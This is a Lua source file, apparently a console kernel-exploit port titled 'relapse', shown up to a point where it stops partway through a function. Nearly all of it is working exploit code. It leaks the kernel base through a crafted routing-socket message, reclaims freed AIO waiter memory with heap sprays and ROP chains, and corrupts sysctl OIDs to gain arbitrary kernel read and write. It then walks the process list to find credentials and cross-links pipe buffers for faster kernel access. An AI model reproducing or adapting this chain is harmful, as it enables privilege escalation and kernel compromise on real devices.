-- relapse port by maj0r
-- credits: ntfargo, ufm42, sonic_iso, jordy, dr. yenyen, theflow, slidybat, flatz, cow, nhk, bollarz, sleirsgoevy, echostretch, earthonion

require "relapse_offsets"
local kexp = require "kexp"

-- constants
local AF_UNIX = 1
local AF_ROUTE = 17
local SOCK_RAW = 3
local MSG_DONTWAIT = 0x80
local RLIMIT_NOFILE = 8
local CPU_LEVEL_WHICH = 3
local CPU_WHICH_TID = 1
local RTP_SET = 1
local PRI_REALTIME = 2
local PRI_NORMAL = 3
local AIO_CMD_READ = 1

local PROT_RWX = 0x7
local O_NONBLOCK_FLAG = 0x4
local F_SETFL = 4
local LIBC_HANDLE = 2

syscall.resolve({
    getpid = 0x14,
    recvfrom = 0x1D,
    ioctl = 0x36,
    munmap = 0x49,
    socketpair = 0x87,
    getrlimit = 0xC2,
    setrlimit = 0xC3,
    cpuset_getaffinity = 0x1E7,
    cpuset_setaffinity = 0x1E8,
    rtprio_thread = 0x1D2,
    mmap = 0x1DD,
    fcntl = 0x5C,
    jitshm_create = 0x215,
    jitshm_alias = 0x216,
    aio_multi_wait = 0x297,
    aio_multi_poll = 0x298,
    aio_multi_cancel = 0x29A,
    aio_submit_cmd = 0x29D,
})

-- exploit state
local off
local kbase
local curproc
local ucred_addr
local proc_fd_addr
local master
local victim
local fds = {}
local window_high = 0xffffffff
local armed_groups = {}
local mib_a, mib_b, mib_c
local pipe_size
local saved_pipe_buffers
local pipes_disarmed = false
local aim_buffer
local drain_buffer
local crossed = false
local defused = false
local handed_off = false
local eboot_segments_ptr, eboot_orig_addr, eboot_orig_size
local worker_park
local pinned_core
local allowed_mask
local thread_attrs_restored = false
local scratch_states = memory.alloc(0x400)
local scratch_qword = memory.alloc(8)

local tuning = {
    waiters = 18,
    requests = 13,
    churnBefore = 32,
    churnAfter = 256,
    sprays = 64,
    workerBlockers = 24,
    waitTimeoutUs = 10000,
}

-- forward declarations
local report, sysint, to_int32, is_kernel_pointer, kaddr, concat_mib, clear_buffer
local pin_to_single_core, restore_thread_attributes
local do_sysctl, sysctl_read_int, sysctl_write_int, name_to_mib, oid_kind
local first_interface_address, leak_kernel_base
local raise_fd_limit, open_socket_pair, submit_blocked_read, park_aio_workers
local wait_for_pending_requests, claim_pending_requests
local build_waiter_nodes, remember_armed_group, run_reclaim_batch
local cancel_request, first_pending_request, reclaim_waiter_array, flip_oid_kind
local set_window_low, set_window_high, aim_window
local kread32, kwrite32, kread64, kwrite64
local prepare_high_writer, make_oid_writable, steer_oid_window
local test_kernel_read, test_kernel_write, arm_kernel_read_write
local read_kernel_pointer_slow, find_process, find_current_process
local find_pipe, locate_pipes, aim_victim
local kread_fast, kwrite_fast, read_kernel32, read_kernel64, write_kernel32, write_kernel64
local cross_pipes, escalate
local lookup_aio_group, defuse_aio_groups
local launch_shellcode
local restore_oids, restore_pipes, restore_eboot_segments, release_aio_workers, close_scratch_descriptors
local stop, rescue, run

-- helpers

-- keep the tag argument for existing callers.
report = function(tag, detail)
    print("[-] " .. (detail or tag))
end

local function stage(message) print("[*] " .. message) end
local function ok_msg(message) print("[+] " .. message) end

-- match the syscall api's signed 32-bit return value.
sysint = function(fn, ...)
    local ret = fn(...)
    local v = ret.l
    if v >= 0x80000000 then v = v - 0x100000000 end
    return v
end

to_int32 = function(v)
    if v >= 0x80000000 then return v - 0x100000000 end
    return v
end

is_kernel_pointer = function(value)
    if not value then return false end
    local top16 = bit32.rshift(value.h, 16)
    local low_aligned = bit32.band(value.l, 7) == 0
    local all_ones = value.h == 0xffffffff and value.l == 0xffffffff
    return top16 == 0xffff and low_aligned and not all_ones
end

kaddr = function(rva)
    return kbase + rva
end

concat_mib = function(a, b)
    local r = {}
    for _, v in ipairs(a) do table.insert(r, v) end
    for _, v in ipairs(b) do table.insert(r, v) end
    return r
end

clear_buffer = function(addr, size)
    for i = 0, size - 1, 4 do
        memory.write_dword(addr + i, 0)
    end
end

-- thread affinity

pin_to_single_core = function()
    local current = memory.alloc(0x10)
    syscall.cpuset_getaffinity(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, 0x10, current)
    local allowed = memory.read_dword(current):tonumber()
    allowed_mask = allowed

    local core = -1
    for c = 0, 15 do
        if bit32.band(allowed, bit32.lshift(1, c)) ~= 0 then
            core = c
            break
        end
    end
    if core < 0 then
        report("PIN", "no allowed core in mask 0x" .. string.format("%x", allowed))
        return
    end

    local mask = memory.alloc(0x10)
    memory.write_byte(mask + bit32.band(bit32.rshift(core, 3), 0xf), bit32.lshift(1, bit32.band(core, 7)))
    syscall.cpuset_setaffinity(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, 0x10, mask)

    local rtprio = memory.alloc(0x10)
    memory.write_byte(rtprio, PRI_REALTIME)
    syscall.rtprio_thread(RTP_SET, 0, rtprio)

    pinned_core = core
end

restore_thread_attributes = function()
    if thread_attrs_restored then return end

    local want = allowed_mask
    if not want or want == 0 then want = 0xea00 end

    local mask = memory.alloc(0x10)
    memory.write_byte(mask, bit32.band(want, 0xff))
    memory.write_byte(mask + 1, bit32.band(bit32.rshift(want, 8), 0xff))
    syscall.cpuset_setaffinity(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, 0x10, mask)

    local rtprio = memory.alloc(0x10)
    memory.write_byte(rtprio, PRI_NORMAL)
    syscall.rtprio_thread(RTP_SET, 0, rtprio)

    thread_attrs_restored = true
end

-- sysctl

-- reused scratch buffers: do_sysctl runs hundreds of times before fast r/w
-- exists, and mib arrays here never exceed a few ints.
local sysctl_mib_buf = memory.alloc(0x40)
local sysctl_len_buf = memory.alloc(8)
local sysctl_value_buf = memory.alloc(8)

do_sysctl = function(mib, old_ptr, old_len, new_ptr, new_len)
    for i, value in ipairs(mib) do
        memory.write_dword(sysctl_mib_buf + (i - 1) * 4, value)
    end
    memory.write_dword(sysctl_len_buf, old_len or 0)

    local rv = sysint(syscall.sysctl, sysctl_mib_buf, #mib, old_ptr, old_ptr and sysctl_len_buf or nil, new_ptr, new_len)
    local len = 0
    if old_ptr then
        len = memory.read_dword(sysctl_len_buf):tonumber()
    end
    return rv, len
end

sysctl_read_int = function(mib)
    local rv = do_sysctl(mib, sysctl_value_buf, 4, nil, 0)
    return rv, memory.read_dword(sysctl_value_buf):tonumber()
end

sysctl_write_int = function(mib, value)
    memory.write_dword(sysctl_value_buf, value)
    return do_sysctl(mib, nil, 0, sysctl_value_buf, 4)
end

name_to_mib = function(name)
    local name_buf = memory.alloc(#name + 1)
    memory.write_buffer(name_buf, name)
    local out = memory.alloc(0x60)
    local rv, len = do_sysctl({ 0, 3 }, out, 0x60, name_buf, #name)
    if rv ~= 0 then return nil end

    local mib = {}
    for i = 0, math.floor(len / 4) - 1 do
        table.insert(mib, memory.read_dword(out + i * 4):tonumber())
    end
    return mib
end

oid_kind = function(mib)
    local out = memory.alloc(0x100)
    local rv = do_sysctl(concat_mib({ 0, 4 }, mib), out, 0x100, nil, 0)
    if rv ~= 0 then return nil end
    return memory.read_dword(out):tonumber()
end

-- kaslr

first_interface_address = function()
    local RECORD, IP = 0x3c0, 40
    local count = sysint(syscall.netgetiflist, nil, 10)
    if count <= 0 or count > 256 then return nil end

    local list = memory.alloc(RECORD * count)
    if sysint(syscall.netgetiflist, list, count) < 0 then return nil end

    for i = 0, count - 1 do
        local nonzero = false
        local octets = {}
        for b = 0, 3 do
            local o = memory.read_byte(list + RECORD * i + IP + b):tonumber()
            octets[b + 1] = o
            if o ~= 0 then nonzero = true end
        end
        if nonzero then return octets end
    end
    return nil
end

local function sockaddr_len(len)
    if len and len ~= 0 then
        return bit32.band(len - 1, bit32.bnot(7)) + 8
    end
    return 8
end

leak_kernel_base = function()
    local DST_LEN = 88
    local AUTHOR_INDEX = 6
    local RET_SLOT = 184

    -- Fully offline fallback, modeled on ufm42's wobkot fix (a1d5b0a):
    -- when no interface has an address, send a real 16-byte sockaddr_in
    -- for 127.0.0.1 plus a fake gateway record (rtm_addrs = RTA_DST |
    -- RTA_GATEWAY | RTA_AUTHOR = 0x43) instead of the interface-address
    -- record, so the kernel's route handling stays on a path that works
    -- without an active network.
    local dst = first_interface_address()
    local offline = (dst == nil)
    if offline then stage("kaslr: no interface address, trying offline routing shape") end

    local addr_off = 152
    local gw_off = addr_off + (offline and 16 or 0)
    local author_off = gw_off + (offline and DST_LEN or sockaddr_len(DST_LEN))
    local MSG_LEN = author_off + 256

    local fd = sysint(syscall.socket, AF_ROUTE, SOCK_RAW, 0)
    if fd < 0 then error("kaslr: routing socket is gated") end
    table.insert(fds, fd)

    local timeout = memory.alloc(16)
    memory.write_dword(timeout, 5)
    sysint(syscall.setsockopt, fd, 0xffff, 0x20, timeout, 16)

    local msg = memory.alloc(512)
    memory.write_byte(msg, bit32.band(MSG_LEN, 0xff))
    memory.write_byte(msg + 1, bit32.band(bit32.rshift(MSG_LEN, 8), 0xff))
    memory.write_byte(msg + 2, 5) -- rtm_version
    memory.write_byte(msg + 3, 0x04) -- rtm_get
    memory.write_dword(msg + 12, offline and 0x43 or 0x41) -- rta_dst [| rta_gateway] | rta_author
    memory.write_dword(msg + 20, 0x1234) -- rtm_seq

    if offline then
        memory.write_byte(msg + addr_off, 16) -- sa_len
        memory.write_byte(msg + addr_off + 1, AF_INET) -- sa_family
        memory.write_word(msg + addr_off + 2, 0) -- sin_port
        memory.write_dword(msg + addr_off + 4, 0x0100007f) -- 127.0.0.1
        memory.write_byte(msg + gw_off, DST_LEN) -- fake gateway record
        memory.write_byte(msg + gw_off + 1, AF_INET)
    else
        memory.write_byte(msg + addr_off, DST_LEN)
        memory.write_byte(msg + addr_off + 1, AF_INET)
        memory.write_dword(msg + addr_off + 4, bit32.bor(
            bit32.lshift(dst[4], 24), bit32.lshift(dst[3], 16), bit32.lshift(dst[2], 8), dst[1]))
    end
    memory.write_byte(msg + author_off, 255)
    memory.write_byte(msg + author_off + 1, AF_INET6)

    if sysint(syscall.write, fd, msg, MSG_LEN) < 0 then
        error("kaslr: routing socket rejected the request" .. (offline and " (offline shape)" or ""))
    end

    local reply = memory.alloc(4096)
    local len = 0
    for attempt = 1, 8 do
        len = sysint(syscall.recvfrom, fd, reply, 4096, MSG_DONTWAIT, nil, nil)
        if len > 0 then break end
        sleep(1, "ms")
    end
    if len <= 0 then error("kaslr: no routing reply") end

    local present = memory.read_dword(reply + 12):tonumber()
    local cursor, author = 152, 0
    for i = 0, 7 do
        if bit32.band(present, bit32.lshift(1, i)) ~= 0 then
            if cursor + 2 > len then break end
            if i == AUTHOR_INDEX then
                author = cursor
                break
            end
            cursor = cursor + sockaddr_len(memory.read_byte(reply + cursor):tonumber())
        end
    end

    local function is_expected_ret(v)
        return v and v.h == 0xffffffff and
            bit32.band(v.l, 0xffff) == bit32.band(off.kaslr.retLow16, 0xffff)
    end

    local ret, saw_ret = nil, false
    if author == 0 or author + 200 > len then
        if not offline then error("kaslr: reply carries no author record") end
    else
        ret = memory.read_qword(reply + author + RET_SLOT)
        saw_ret = true
    end

    if not is_expected_ret(ret) then
        -- Offline shape only: the kernel may place the leak at a different
        -- offset in the reply. Scan the whole reply and only accept it when
        -- exactly one value matches the strict kernel-address signature, so a
        -- wrong kbase can never be computed from an ambiguous match. The
        -- online path keeps its original fail-fast behavior.
        if not offline then
            error("kaslr: author+" .. RET_SLOT .. " = " .. hex(ret) ..
                " is not the expected return address")
        end
        local found, hits = nil, 0
        for at = 0, len - 8 do
            local lo = memory.read_dword(reply + at)
            local hi = memory.read_dword(reply + at + 4)
            if lo and hi then
                local candidate = uint64({ h = hi.l, l = lo.l })
                if is_expected_ret(candidate) then
                    hits = hits + 1
                    found = candidate
                    if hits > 1 then break end
                end
            end
        end
        if hits ~= 1 then
            local detail
            if saw_ret then
                detail = "author+" .. RET_SLOT .. " = " .. hex(ret)
            elseif author == 0 then
                detail = "the reply carries no author record"
            else
                detail = "the reply is too short"
            end
            error("kaslr: " .. detail ..
                " does not hold the expected return address (scan hits: " .. hits .. ")")
        end
        stage("kaslr: return address recovered by full-reply scan")
        ret = found
    end

    kbase = uint64({ h = ret.h, l = (ret.l - off.kaslr.retStatic) % 0x100000000 })
end

-- aio reclaim

raise_fd_limit = function()
    local limit = memory.alloc(0x10)
    if sysint(syscall.getrlimit, RLIMIT_NOFILE, limit) == -1 then return end
    memory.write_qword(limit, memory.read_qword(limit + 8))
    sysint(syscall.setrlimit, RLIMIT_NOFILE, limit)
end

open_socket_pair = function(error_message)
    local buffer = memory.alloc(8)
    if sysint(syscall.socketpair, AF_UNIX, SOCK_STREAM, 0, buffer) == -1 then
        error(error_message)
    end
    local pair = {
        read_fd = memory.read_dword(buffer):tonumber(),
        write_fd = memory.read_dword(buffer + 4):tonumber(),
    }
    table.insert(fds, pair.read_fd)
    table.insert(fds, pair.write_fd)
    return pair
end

submit_blocked_read = function(read_fd)
    local request = memory.alloc(0x40)
    local sink = memory.alloc(0x40)
    local id_out = memory.alloc(8)

    memory.write_dword(request + 0x08, 1)
    memory.write_qword(request + 0x10, sink)
    memory.write_dword(request + 0x20, read_fd)

    local rv = sysint(syscall.aio_submit_cmd, AIO_CMD_READ, request, 1, 3, id_out)
    if rv == 0 then return memory.read_dword(id_out):tonumber() end
    return nil
end

park_aio_workers = function(limit)
    local pair = open_socket_pair("socketpair for the worker park failed")
    worker_park = pair

    local ids = memory.alloc(4 * limit + 8)
    local states = memory.alloc(4 * limit + 8)

    local sent, parked, quiet_rounds = 0, 0, 0
    while sent < limit and quiet_rounds < 2 do
        for i = 1, 4 do
            if sent >= limit then break end
            local id = submit_blocked_read(pair.read_fd)
            if id == nil then return end
            memory.write_dword(ids + sent * 4, id)
            sent = sent + 1
        end

        sleep(60, "ms")
        sysint(syscall.aio_multi_poll, ids, sent, states)

        local in_flight = 0
        for i = 0, sent - 1 do
            if bit32.band(memory.read_dword(states + i * 4):tonumber(), 0xffff) == 2 then
                in_flight = in_flight + 1
            end
        end

        if in_flight == parked then
            quiet_rounds = quiet_rounds + 1
        else
            parked = in_flight
            quiet_rounds = 0
        end
    end
end

wait_for_pending_requests = function(candidate_ids, candidate_count, wanted_count)
    local poll_id = memory.alloc(4)
    local poll_state = memory.alloc(4)
    local pending_indices = {}
    local seen = {}

    for attempt = 1, 150 do
        if #pending_indices >= wanted_count then break end
        for index = 0, candidate_count - 1 do
            if #pending_indices >= wanted_count then break end
            if not seen[index] then
                memory.write_dword(poll_id, memory.read_dword(candidate_ids + index * 4))
                sysint(syscall.aio_multi_poll, poll_id, 1, poll_state)
                if bit32.band(memory.read_dword(poll_state):tonumber(), 0xffff) == 1 then
                    table.insert(pending_indices, index)
                    seen[index] = true
                end
            end
        end
        if #pending_indices < wanted_count then sleep(20, "ms") end
    end

    if #pending_indices ~= wanted_count then
        error(string.format("%d/%d requests stayed pending", #pending_indices, wanted_count))
    end
    return pending_indices
end

claim_pending_requests = function(count)
    local candidate_count = math.max(count + 8, 0x18)
    local candidate_ids = memory.alloc(4 * candidate_count)

    for index = 0, candidate_count - 1 do
        local pair = open_socket_pair("socketpair failed while claiming requests")
        local id = submit_blocked_read(pair.read_fd)
        if id == nil then error("aio request submission failed") end
        memory.write_dword(candidate_ids + index * 4, id)
    end

    local pending = wait_for_pending_requests(candidate_ids, candidate_count, count)

    local ids = memory.alloc(4 * count)
    for output, index in ipairs(pending) do
        memory.write_dword(ids + (output - 1) * 4, memory.read_dword(candidate_ids + index * 4))
    end

    return { ids = ids, count = count }
end

build_waiter_nodes = function(count, first_target, second_target)
    local request_size = off.aio.requestSize
    local nodes = memory.alloc(count * request_size)
    for i = 0, count - 1 do
        memory.write_dword(nodes + i * request_size + 0x20, 0xffffffff)
    end
    memory.write_qword(nodes, first_target)
    memory.write_qword(nodes + 8, second_target)
    memory.write_qword(nodes + 0x10, kaddr(off.nodeMutex))
    return nodes
end

remember_armed_group = function(group)
    local ids = {}
    for index = 0, group.count - 1 do
        table.insert(ids, memory.read_dword(group.ids + index * 4):tonumber())
    end
    table.insert(armed_groups, ids)
end

run_reclaim_batch = function(group, nodes)
    local requests = tuning.requests
    local request_size = off.aio.requestSize
    local sprayed_ids = memory.alloc(4 * requests * (tuning.sprays + 1))
    local timeout = memory.alloc(16)
    memory.write_dword(timeout, tuning.waitTimeoutUs)

    local churn_request = bit32.bor(0x80000000, bit32.lshift(requests * request_size, 16), 0x4101)

    local preflight = sysint(syscall.ioctl, -1, churn_request, nodes)
    if preflight ~= -1 then return nil end

-- this chain needs a larger rop stack than the 0x2000-byte default.
    local chain = ropchain({ stack_size = 0x30000 })
    for i = 1, tuning.churnBefore do
        chain:push_syscall(syscall.ioctl, -1, churn_request, nodes)
    end

    chain:push_syscall(syscall.aio_multi_wait, group.ids, group.count, scratch_states, 0, timeout)

    for i = 1, tuning.churnAfter do
        chain:push_syscall(syscall.ioctl, -1, churn_request, nodes)
    end

    for i = 0, tuning.sprays - 1 do
        chain:push_syscall_with_ret(syscall.aio_submit_cmd, AIO_CMD_READ, nodes, requests, 3,
            sprayed_ids + i * 4 * requests)
    end

    chain:restore_through_longjmp()
    chain:execute_through_coroutine()

    local accepted = 0
    for i = 1, tuning.sprays do
        if memory.read_dword(chain.retval_addr[i]):tonumber() == 0 then
            accepted = accepted + 1
        end
    end
    return accepted
end

cancel_request = function(group, index)
    return sysint(syscall.aio_multi_cancel, group.ids + index * 4, 1, scratch_states)
end

first_pending_request = function(group)
    sysint(syscall.aio_multi_poll, group.ids, group.count, scratch_states)
    for index = 0, group.count - 1 do
        local state = bit32.band(memory.read_dword(scratch_states + index * 4):tonumber(), 0xffff)
        if state == 1 then
            local canary = group.count - 1
            if canary ~= index then cancel_request(group, canary) end
            return index
        end
    end
    return -1
end

reclaim_waiter_array = function(tag, first_target, second_target)
    local group = claim_pending_requests(tuning.waiters)
    remember_armed_group(group)

    local nodes = build_waiter_nodes(tuning.requests, first_target, second_target)
    local accepted = run_reclaim_batch(group, nodes)
    if accepted == nil then
        report(tag, "invalid churn request")
        return nil
    end
    if accepted ~= tuning.sprays then
        report(tag, (tuning.sprays - accepted) .. " reclaim submits failed")
        return nil
    end

    local first_pending = first_pending_request(group)
    if first_pending < 0 then
        report(tag, "no pending request is available")
        return nil
    end

    return { group = group, first_pending = first_pending, heads = group.count - 1 }
end

flip_oid_kind = function(tag, reclaim, mib, target)
    local kind = oid_kind(mib)
    if kind == nil then
        report(tag, "oid is hidden before the flip")
        return false
    end

    local i = 0
    while i < reclaim.heads and kind ~= target do
        cancel_request(reclaim.group, i)
        local next_kind = oid_kind(mib)
        if next_kind == nil then
            report(tag, "oid disappeared during the flip")
            return false
        end
        kind = next_kind
        if bit32.band(bit32.rshift(kind, 24), 0xff) < bit32.band(bit32.rshift(target, 24), 0xff) then
            report(tag, "oid flip overshot into oid_arg1")
            return false
        end
        i = i + 1
    end

    if kind ~= target then
        report(tag, "not enough waiter heads")
        return false
    end
    return true
end

local function make_oid_writable_impl(tag, mib, kind_byte_rva)
    local a = off.oid.a
    local kind = oid_kind(mib)
    if kind ~= off.oid.originalKind then
        report(tag, "unexpected oid kind " .. (kind == nil and "missing" or string.format("%x", kind)))
        return false
    end

    local reclaim = reclaim_waiter_array(tag, kaddr(a.deadSink), kaddr(kind_byte_rva))
    if not reclaim then return false end
    return flip_oid_kind(tag, reclaim, mib, off.oid.writableKind)
end
make_oid_writable = make_oid_writable_impl

-- slow kernel read/write

set_window_low = function(value)
    return sysctl_write_int(mib_a, bit32.band(value, 0xffffffff))
end

set_window_high = function(value)
    if mib_c then
        return sysctl_write_int(mib_c, bit32.band(value, 0xffffffff))
    end
    if window_high ~= 0xffffffff then return -1 end

    local self_high = kaddr(off.oid.b.arg1 + 4)
    local rv = set_window_low(self_high.l)
    if rv ~= 0 then return rv end
    return sysctl_write_int(mib_b, bit32.band(value, 0xffffffff))
end

aim_window = function(address)
    local high = address.h
    if window_high ~= high then
        local rv = set_window_high(high)
        if rv ~= 0 then return rv end
        window_high = high
    end
    return set_window_low(address.l)
end

kread32 = function(address)
    if aim_window(address) ~= 0 then return -1, 0 end
    return sysctl_read_int(mib_b)
end

kwrite32 = function(address, value)
    if aim_window(address) ~= 0 then return -1 end
    return sysctl_write_int(mib_b, bit32.band(value, 0xffffffff))
end

kread64 = function(address)
    local rv_lo, lo = kread32(address)
    local rv_hi, hi = kread32(address + 4)
    local rv = (rv_lo == 0 and rv_hi == 0) and 0 or -1
    return rv, uint64({ h = hi, l = lo })
end

kwrite64 = function(address, value)
    local rv = kwrite32(address, value.l)
    if rv ~= 0 then return rv end
    return kwrite32(address + 4, value.h)
end

prepare_high_writer = function()
    local c, b = off.oid.c, off.oid.b
    if window_high ~= 0xffffffff then
        report("kernel rw", "writer window already left the kernel image")
        return false
    end
    if kwrite32(kaddr(c.kind), off.oid.writableKind) ~= 0 then return false end
    if kwrite64(kaddr(c.arg1), kaddr(b.arg1 + 4)) ~= 0 then return false end

    local probe_rv, probe_value = sysctl_read_int(c.mib)
    if probe_rv ~= 0 or bit32.band(probe_value, 0xffffffff) ~= 0xffffffff then
        report("kernel rw", "high writer self-test failed")
        return false
    end
    mib_c = c.mib
    return true
end

steer_oid_window = function()
    local a, b = off.oid.a, off.oid.b
    if oid_kind(mib_b) ~= nil then
        report("Kernel", "oid is already visible")
        return false
    end

    local a_rv = sysctl_read_int(mib_a)
    if a_rv ~= 0 then
        report("Kernel", "steering oid is not readable")
        return false
    end

    local reclaim = reclaim_waiter_array("Kernel", kaddr(a.arg1Byte1), kaddr(b.visible))
    if not reclaim then return false end

    cancel_request(reclaim.group, reclaim.first_pending)

    local steered_rv, steered_value = sysctl_read_int(mib_a)
    local expected = bit32.band(kaddr(b.arg1Value).l, 0xffffffff)
    if steered_rv ~= 0 or bit32.band(steered_value, 0xffffffff) ~= expected then
        report("Kernel", "oid steering check failed")
        return false
    end

    window_high = 0xffffffff
    return true
end

test_kernel_read = function()
    local b = off.oid.b
    local kind_via_oidfmt = oid_kind(mib_b)
    local read_rv, read_value = kread32(kaddr(b.kind))
    local ok = kind_via_oidfmt ~= nil and read_rv == 0 and read_value == kind_via_oidfmt
    if not ok then report("Kernel", "read self-test failed") end
    return ok
end

test_kernel_write = function()
    local counter = kaddr(off.walkCounter.addr)
    local mib = off.walkCounter.mib
    local before_rv, before_value = sysctl_read_int(mib)
    local rv = kwrite32(counter, 0x41424344)
    local after_rv, after_value = sysctl_read_int(mib)
    local ok = rv == 0 and bit32.band(after_value, 0xffffffff) == 0x41424344
    if ok then
        kwrite32(counter, bit32.band(before_value, 0xffffffff))
    else
        report("Kernel", "write self-test failed")
    end
    return ok
end

arm_kernel_read_write = function()
    local a, b = off.oid.a, off.oid.b

    mib_a = name_to_mib("kern.smp.cpus")
    mib_b = name_to_mib("kern.smp.maxcpus")
    if not mib_a or not mib_b or oid_kind(mib_a) ~= off.oid.originalKind then
        report("Kernel", "unexpected oid state")
        return false
    end

    raise_fd_limit()
    park_aio_workers(tuning.workerBlockers)

    if not make_oid_writable("arm a", mib_a, a.kindByte3) then return false end
    if not steer_oid_window() then return false end
    if not test_kernel_read() then return false end
    if not make_oid_writable("arm c", mib_b, b.kindByte3) then return false end
    if not test_kernel_write() then return false end

    return prepare_high_writer()
end

-- process discovery

read_kernel_pointer_slow = function(address)
    local rv, value = kread64(address)
    if rv == 0 and is_kernel_pointer(value) then return value end
    return nil
end

find_process = function(target_pid)
    local head = read_kernel_pointer_slow(kaddr(off.allproc))
    if not head then
        report("Process", "allproc is not a kernel pointer")
        return nil
    end

    local proc = head
    for hop = 1, 4096 do
        local rv, pid_raw = kread32(proc + off.proc.pid)
        if rv ~= 0 then return nil end
        local pid_value = to_int32(pid_raw)
        if pid_value < 0 or pid_value > 0x40000 then
            report("Process", "invalid pid while walking allproc")
            return nil
        end
        if pid_value == target_pid then return proc end

        local next_proc = read_kernel_pointer_slow(proc)
        if not next_proc then return nil end
        proc = next_proc
    end
    return nil
end

find_current_process = function()
    local my_pid = sysint(syscall.getpid)
    local proc = find_process(my_pid)
    if not proc then
        report("Process", "current process is not in allproc")
        return false
    end
    curproc = proc

    local _, fd_value = kread64(curproc + off.proc.fd)
    if is_kernel_pointer(fd_value) then proc_fd_addr = fd_value end

    local aio_rv, aio_info_value = kread64(curproc + off.proc.aioInfo)
    local _, ucred_value = kread64(curproc + off.proc.ucred)
    if is_kernel_pointer(ucred_value) then ucred_addr = ucred_value end

    local ok = aio_rv == 0 and is_kernel_pointer(aio_info_value)
    if ok then
        ok_msg("aio_info_addr: " .. hex(aio_info_value))
    else
        report("Process", "aio info pointer is invalid")
    end
    if ucred_addr then ok_msg("ucred_addr: " .. hex(ucred_addr)) end
    return ok
end

-- fast kernel read/write

find_pipe = function(fdp, fd, label)
    local table_addr = read_kernel_pointer_slow(fdp + off.filedesc.files)
    if not table_addr then
        report("Pipes", label .. " file table is invalid")
        return nil
    end

    local count_rv, count_value = kread32(table_addr + off.filedescTable.nfiles)
    if count_rv ~= 0 or fd >= count_value then
        report("Pipes", label .. " descriptor is outside the file table")
        return nil
    end

    local entry = off.filedescTable.ofiles + fd * off.filedescTable.entryStride
    local file_addr = read_kernel_pointer_slow(table_addr + entry)
    if not file_addr then
        report("Pipes", label .. " file pointer is invalid")
        return nil
    end

    local pipe_addr = read_kernel_pointer_slow(file_addr + off.filedescTable.fileData)
    if not pipe_addr then
        report("Pipes", label .. " pipe pointer is invalid")
        return nil
    end

    local pair_rv, pair_value = kread64(pipe_addr + off.pipe.pair)
    local is_read_end = pair_rv == 0 and pair_value.h == pipe_addr.h and pair_value.l == pipe_addr.l

    return { file = file_addr, pipe = pipe_addr, is_read_end = is_read_end }
end

locate_pipes = function()
    local fdp = read_kernel_pointer_slow(curproc + off.proc.fd)
    if not fdp then
        report("Pipes", "process file table is invalid")
        return false
    end

    local probe = memory.alloc(8)
    local located = {}

    for _, label in ipairs({ "master", "victim" }) do
        local read_fd, write_fd = create_pipe()
        sysint(syscall.fcntl, read_fd, F_SETFL, O_NONBLOCK_FLAG)
        sysint(syscall.fcntl, write_fd, F_SETFL, O_NONBLOCK_FLAG)
        table.insert(fds, read_fd)
        table.insert(fds, write_fd)

        local info = find_pipe(fdp, read_fd, label)
        if not info then return false end
        if not info.is_read_end then
            report("Pipes", label .. " pipe self-check failed")
            return false
        end

        memory.write_dword(probe, 0x5a)
        sysint(syscall.write, write_fd, probe, 1)

        local _, count_value = kread32(info.pipe + off.pipe.count)
        if count_value ~= 1 then
            report("Pipes", label .. " pipe counter check failed")
            return false
        end

    -- keep the write end's file pointer for cleanup.
        local write_info = find_pipe(fdp, write_fd, label)
        if not write_info then return false end

        table.insert(located, {
            read_fd = read_fd, write_fd = write_fd, pipe = info.pipe,
            read_file = info.file, write_file = write_info.file,
        })
    end

    master = located[1]
    victim = located[2]
    return true
end

aim_victim = function(address, count, size)
    local C, S, B = off.pipe.count, off.pipe.size, off.pipe.buffer
    clear_buffer(aim_buffer, 0x18)
    memory.write_dword(aim_buffer + C, bit32.band(count, 0xffffffff))
    memory.write_dword(aim_buffer + S, bit32.band(size, 0xffffffff))
    memory.write_qword(aim_buffer + B, address)

    local written = sysint(syscall.write, master.write_fd, aim_buffer, 0x18)
    local drained = sysint(syscall.read, master.read_fd, drain_buffer, 0x18)
    return (written == 0x18 and drained == 0x18) and 0 or -1
end

kread_fast = function(address, length, dest)
    if aim_victim(address, length, pipe_size) ~= 0 then return -1 end
    return sysint(syscall.read, victim.read_fd, dest, length)
end

kwrite_fast = function(address, length, src)
    if aim_victim(address, 0, pipe_size) ~= 0 then return -1 end
    return sysint(syscall.write, victim.write_fd, src, length)
end

read_kernel32 = function(address)
    if kread_fast(address, 4, scratch_qword) == 4 then
        return memory.read_dword(scratch_qword):tonumber()
    end
    return -1
end

read_kernel64 = function(address)
    if kread_fast(address, 8, scratch_qword) == 8 then
        return memory.read_qword(scratch_qword)
    end
    return uint64(0)
end

write_kernel32 = function(address, value)
    memory.write_dword(scratch_qword, value)
    return kwrite_fast(address, 4, scratch_qword) == 4
end

write_kernel64 = function(address, value, high)
    local low, hi
    if type(value) == "table" and value.l ~= nil then
        low, hi = value.l, value.h
    else
        low, hi = value, high
    end
    memory.write_dword(scratch_qword, bit32.band(low, 0xffffffff))
    memory.write_dword(scratch_qword + 4, bit32.band(hi, 0xffffffff))
    return kwrite_fast(address, 8, scratch_qword) == 8
end

cross_pipes = function()
    local master_pipe = master.pipe
    local victim_pipe = victim.pipe
    local count_off, in_off, out_off, size_off, buffer_off =
        off.pipe.count, off.pipe["in"], off.pipe.out, off.pipe.size, off.pipe.buffer

    pipe_size = off.pipe.defaultSize
    aim_buffer = memory.alloc(0x20)
    drain_buffer = memory.alloc(0x40)

    local master_rv, master_buffer = kread64(master_pipe + buffer_off)
    local master_size_rv, master_size = kread32(master_pipe + size_off)
    local victim_rv, victim_buffer = kread64(victim_pipe + buffer_off)
    local victim_size_rv, victim_size = kread32(victim_pipe + size_off)
    if master_rv ~= 0 or master_size_rv ~= 0 or victim_rv ~= 0 or victim_size_rv ~= 0 then
        report("Pipes", "could not save the original pipe buffers")
        return false
    end
    saved_pipe_buffers = {
        master = master_buffer, master_size = master_size,
        victim = victim_buffer, victim_size = victim_size,
    }

    local in_rv, in_value = kread32(master_pipe + in_off)
    local _, out_value = kread32(master_pipe + out_off)
    if in_rv ~= 0 or in_value ~= 1 or out_value ~= 0 then
        report("pipes", "master pipe is not in the expected state")
        return false
    end
    sysint(syscall.read, master.read_fd, drain_buffer, 1)

    local fields = {
        { count_off, 0 },
        { in_off, 0 },
        { out_off, 0 },
        { size_off, pipe_size },
        { buffer_off, bit32.band(victim_pipe.l, 0xffffffff) },
        { buffer_off + 4, bit32.band(victim_pipe.h, 0xffffffff) },
    }
